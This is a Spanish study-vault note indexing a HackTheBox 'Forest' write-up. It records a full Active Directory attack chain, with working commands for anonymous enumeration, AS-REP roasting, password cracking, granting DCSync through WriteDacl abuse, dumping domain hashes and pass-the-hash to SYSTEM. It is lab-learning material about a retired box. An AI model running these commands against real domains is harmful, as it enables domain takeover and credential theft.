---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Forest"
formato: máquina
leido: 
aliases:
  - HTB Forest
  - Forest
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-forest

## De qué va

Máquina **Forest** de HackTheBox (Windows, Controlador de Dominio, dificultad Media, retirada). Kill-chain de **AD sin credencial → Domain Admin**, el recorrido canónico: enumeración anónima → **AS-REP Roasting** de una cuenta de servicio → foothold → abuso de **ACL (WriteDacl vía Account Operators)** para concederse **DCSync** → volcado del hash de Administrator → **Pass-the-Hash**.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta y los comandos que funcionaron. Datos de un box retirado = públicos, no caducan. Dominio = `htb.local` (DC en `10.10.10.X`); atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` (DC `htb.local`) → **LDAP anónimo** / `rpcclient enumdomusers` → `svc-alfresco` con pre-auth Kerberos desactivada → **AS-REP Roasting** → crack `s3rvice` → **evil-winrm** → BloodHound: `svc-alfresco ∈ Account Operators`, y `Exchange Windows Permissions` con **WriteDacl** sobre el dominio → creo usuario, lo meto en EWP → me concedo **DCSync** → `secretsdump` → hash NTLM de Administrator → **Pass-the-Hash** (`psexec`) → SYSTEM.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Active Directory]]
>
> 1. `nmap -p- --min-rate 3000 -sS` + `-sCV` → el combo **53/88/135/139/389/445/464/593/636/3268/5985/9389** grita **Controlador de Dominio**.
> 2. Dominio `htb.local` → `/etc/hosts`. Puertos clave: Kerberos (88), LDAP (389/3268), SMB (445), WinRM (5985, vía de entrada si consigo creds).

^recon

## Enumeración anónima del dominio

> **Técnica:** [[Enumeración LDAP del directorio]] · [[MOC - AD enumeración]]
>
> 1. **LDAP anonymous bind**: `ldapsearch -x -H ldap://10.10.10.X -b "dc=htb,dc=local"` responde sin credencial → mala config que deja enumerar todo el directorio. Automatizo con `windapsearch --dc-ip 10.10.10.X -U`.
> 2. **Alternativa por RPC**: `rpcclient -U "" 10.10.10.X -N` → `enumdomusers`. Limpio los RID con `grep -oP '\[.*?\]'` para quedarme la lista de usuarios.
> 3. Entre cuentas de Exchange y HealthMailbox aparece una cuenta de servicio: **`svc-alfresco`**. Alfresco + Kerberos → esas cuentas suelen traer **pre-autenticación desactivada** (`DONT_REQ_PREAUTH`).

^enum

## AS-REP Roasting → foothold

> **Técnica:** [[AS-REP roasting]] · [[AD roasting - matriz de referencia]] · [[Cracking offline - matriz de referencia]]
>
> 1. Con pre-auth off puedo pedir el AS-REP sin credencial: `impacket-GetNPUsers htb.local/svc-alfresco -dc-ip 10.10.10.X -no-pass` → hash `$krb5asrep$23$svc-alfresco@HTB.LOCAL:...`.
> 2. Crack offline: `john hash -w=rockyou.txt` → **`s3rvice`**.
> 3. **Confirma:** `evil-winrm -i 10.10.10.X -u svc-alfresco -p s3rvice` → shell como `htb\svc-alfresco`, `user.txt`.

^asrep

## ACL — Account Operators → WriteDacl

> [!warning] El box vivo puede diferir — verificar el camino en BloodHound
> La versión actual de Forest cambió: a veces no expone el `WriteDacl` sino un camino `psremote` que no funciona de forma fiable. Tomar la ruta de abajo como el patrón, no como pasos garantizados contra la instancia viva.
>
> **Técnica:** [[MOC - AD enumeración]] · abuso de ACL `WriteDacl` (candidato a zettel propio)
>
> 1. BloodHound (`SharpHound -c All`, marco `svc-alfresco` como owned). Por membresía anidada, `svc-alfresco ∈ **Account Operators**` (puede crear usuarios y meterlos en grupos no protegidos).
> 2. "Shortest paths": el grupo **`Exchange Windows Permissions`** tiene **`WriteDacl`** sobre el objeto dominio `htb.local` → quien esté ahí puede reescribir la DACL del dominio y concederse DCSync.
> 3. Creo un usuario y lo coloco en EWP (abusando de Account Operators):
>    ```powershell
>    net user pwn abc123! /add /domain
>    net group "Exchange Windows Permissions" pwn /add /domain
>    net localgroup "Remote Management Users" pwn /add
>    ```

^acl

## DCSync

> **Técnica:** [[DCSync]] · [[AD volcado de credenciales - matriz de referencia]] · [[MOC - AD volcado de credenciales]]
>
> 1. Con el `WriteDacl` del grupo, me concedo los derechos de replicación (DCSync) sobre el dominio usando PowerView:
>    ```powershell
>    $cred = New-Object Management.Automation.PSCredential('htb.local\pwn', (ConvertTo-SecureString 'abc123!' -AsPlainText -Force))
>    Add-DomainObjectAcl -Credential $cred -PrincipalIdentity pwn -TargetIdentity 'DC=htb,DC=local' -Rights DCSync
>    ```
> 2. Volcado: `impacket-secretsdump htb.local/pwn:abc123!@10.10.10.X` → hashes NTLM de todo el dominio, incluido `Administrator`.
> 3. **Confirma:** hash NTLM de `Administrator` en mano (`aad3b...:<ntlm>`).

^dcsync

## Pass-the-Hash → SYSTEM

> **Técnica:** [[Pass-the-hash]] · [[MOC - AD movimiento lateral]]
>
> 1. No hace falta la pass en claro: `impacket-psexec administrator@10.10.10.X -hashes aad3b435b51404eeaad3b435b51404ee:<ntlm>`.
> 2. **Confirma:** shell como `nt authority\system`; `root.txt`.

^pth

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Enumeración LDAP del directorio]] · [[AS-REP roasting]] · [[DCSync]] · [[Pass-the-hash]] · [[Cracking offline - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-forest`)
- [ ] Candidato a zettel: **abuso de ACL `WriteDacl` vía Account Operators** → concederse DCSync (la cadena Account Operators → Exchange Windows Permissions → `Add-DomainObjectAcl -Rights DCSync`). No hay nota dedicada; es un privesc de AD muy reutilizable y encaja en [[MOC - AD movimiento lateral]] o un MOC de abuso de ACL.

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Forest es el AD "de libro": cada eslabón es una pieza reutilizable de la cadena roja —enumeración anónima, roasting, abuso de ACL, DCSync, PtH— y por eso es el mejor caso de validación para las notas de AD del vault. El dato jugoso (`s3rvice`, hashes) es de un retirado público: no es dato de cliente.
